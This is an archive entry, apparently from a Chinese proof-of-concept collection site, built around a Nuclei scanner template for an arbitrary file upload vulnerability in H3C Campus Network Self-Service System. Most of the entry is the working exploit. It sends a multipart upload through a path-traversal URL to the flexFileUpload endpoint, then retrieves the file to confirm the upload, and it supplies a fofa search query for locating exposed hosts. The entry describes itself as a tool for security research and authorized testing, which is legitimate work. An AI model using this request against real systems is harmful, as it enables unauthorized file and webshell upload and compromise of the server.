---
title: 'h3c-cnsss-arbitrary-file-upload: H3C CNSSS - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: ''
product: H3C CNSSS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cnsss-arbitrary-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/aDhcmuCFuUv0ljC3HJNduXxHtHsTUFDID95EFFAJXXBmRZy53ZhV6GZFmsmgYujkmCJa1M8iz2pKio4x2CzrUfwLy_HQOYRkIvAq_Jjvsns
references:
- https://s4e.io/tools/h3c-cnsss-arbitrary-file-upload-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cvm-arbitrary-file-upload.yaml
---

# h3c-cnsss-arbitrary-file-upload: H3C CNSSS - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aDhcmuCFuUv0ljC3HJNduXxHtHsTUFDID95EFFAJXXBmRZy53ZhV6GZFmsmgYujkmCJa1M8iz2pKio4x2CzrUfwLy_HQOYRkIvAq_Jjvsns) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H3C CNSSS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

H3C-Campus Network Self-Service System vulnerability allows for arbitrary file uploads. This enables attackers to upload any files they choose, acquire webshells, manipulate server permissions, and access sensitive information.

## PoC

```yaml
id: h3c-cnsss-arbitrary-file-upload

info:
  name: H3C CNSSS - Arbitrary File Upload
  author: s4e-io
  severity: critical
  description: |
    H3C-Campus Network Self-Service System vulnerability allows for arbitrary file uploads. This enables attackers to upload any files they choose, acquire webshells, manipulate server permissions, and access sensitive information.
  reference:
    - https://github.com/wy876/POC/blob/main/H3C-%E6%A0%A1%E5%9B%AD%E7%BD%91%E8%87%AA%E5%8A%A9%E6%9C%8D%E5%8A%A1%E7%B3%BB%E7%BB%9Fflexfileupload%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: header="/selfservice"
  tags: h3c,lfi,instrusive,file-upload,vuln

variables:
  filename: "{{rand_base(10)}}"
  num: "{{rand_int(1000, 9999)}}"

http:
  - raw:
      - |
        POST /imc/primepush/%2e%2e/flexFileUpload HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=---------------WebKitFormBoundaryMmx988TUuintqO4Q

        -----------------WebKitFormBoundaryMmx988TUuintqO4Q
        Content-Disposition: form-data; name="{{filename}}.txt"; filename="{{filename}}.txt"
        Content-Type: application/octet-stream

        {{md5(num)}}
        -----------------WebKitFormBoundaryMmx988TUuintqO4Q--

      - |
        GET /imc/primepush/%2e%2e/flex/topobg/{{filename}}.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2,"{{md5(num)}}")'
          - "status_code_1 == 200 && status_code_2 == 200"
        condition: and
# digest: 4a0a0047304502207e5fbe6756c396f6e9c9f7ccf007b4364db9842591f18e546d41031cafc99d6c022100ce96a8ad2a454f8ac47c8ed42f096ad76ced32cb2154330f1468a95b1542152c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_h3c-cnsss-arbitrary-file-upload-h3c-cnsss-arbitrary-file-upload.yaml`](../../pocs/2025/2025_h3c-cnsss-arbitrary-file-upload-h3c-cnsss-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cnsss-arbitrary-file-upload.yaml
- https://s4e.io/tools/h3c-cnsss-arbitrary-file-upload-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cvm-arbitrary-file-upload.yaml
